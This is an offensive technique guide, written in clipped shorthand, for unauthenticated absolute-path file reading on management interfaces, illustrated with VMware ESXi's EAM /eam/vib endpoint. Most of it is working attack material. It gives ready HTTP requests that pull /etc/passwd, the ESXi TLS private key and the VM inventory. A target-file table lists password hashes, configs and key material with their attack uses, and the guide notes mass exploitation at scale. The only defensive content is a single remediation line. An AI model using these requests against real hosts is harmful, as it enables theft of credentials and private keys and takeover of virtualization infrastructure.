# Unauthenticated Absolute-Path LFI on Management Interfaces

Technique guide for unauth LFI via direct absolute-path injection on management endpoints — illustrated with VMware ESXi EAM service.

---

## Overview

Some mgmt endpoints accept file path as query param + return contents directly. Unsanitized → unauth attacker reads arbitrary files via absolute path.

No traversal sequences (`../`) needed — endpoint maps param value directly to FS path → bare absolute path (`/etc/passwd`) sufficient.

**Severity:** P1 — unauth TLS private key extraction + arbitrary file read.

---

## Indicators of Vulnerability

- Mgmt service endpoint accepts file ID/path param
- Returns file contents in body
- No auth/session required
- Service runs as privileged process

**VMware ESXi/EAM context:** ESX Agent Manager exposes `/eam/vib` on port 443. `id` param passed directly to file read with no path restriction or auth check. Enabled by default on ESXi hosts managed by vCenter.

---

## Exploitation

1. ID mgmt endpoints accepting file path/ID param
2. Probe `/etc/passwd` via absolute path — no traversal encoding needed
3. Confirm response = file contents
4. Escalate: TLS private keys, configs, cred stores

---

## Requests

**Confirm LFI:**
```http
GET /eam/vib?id=/etc/passwd HTTP/1.1
Host: target.example.com
```

**Extract TLS private key:**
```http
GET /eam/vib?id=/etc/vmware/ssl/rui.key HTTP/1.1
Host: target.example.com
```

**Retrieve VM inventory:**
```http
GET /eam/vib?id=/etc/vmware/hostd/vmInventory.xml HTTP/1.1
Host: target.example.com
```

---

## Target Files

| Path | Contents | Impact |
|------|----------|--------|
| `/etc/passwd` | User list | Confirms LFI |
| `/etc/shadow` | Password hashes | Offline cracking |
| `/etc/vmware/ssl/rui.key` | ESXi TLS private key | Impersonate mgmt UI; MITM TLS |
| `/etc/vmware/ssl/rui.crt` | ESXi TLS cert | Pair with key for impersonation |
| `/etc/vmware/config` | ESXi config | Service accounts, secrets |
| `/etc/vmware/hostd/vmInventory.xml` | VM inventory + datastore paths | Enumerate VMs |
| `/var/log/auth.log` | Auth log | User enumeration |

---

## Key Takeaways

- Absolute-path injection simpler + more reliable than relative traversal — try bare absolute paths before `../`
- Mgmt endpoints (hypervisors, appliances, monitoring) = high-value LFI targets — elevated privileges, sensitive key material
- EAM on VMware ESXi: `/eam/vib?id=<path>` unauth by design in affected versions → trivially exploitable
- Internet-exposed mgmt UI → mass exploit at scale with single HTTP request per host
- Remediation: restrict path params to allowlist dir; require auth on all mgmt endpoints
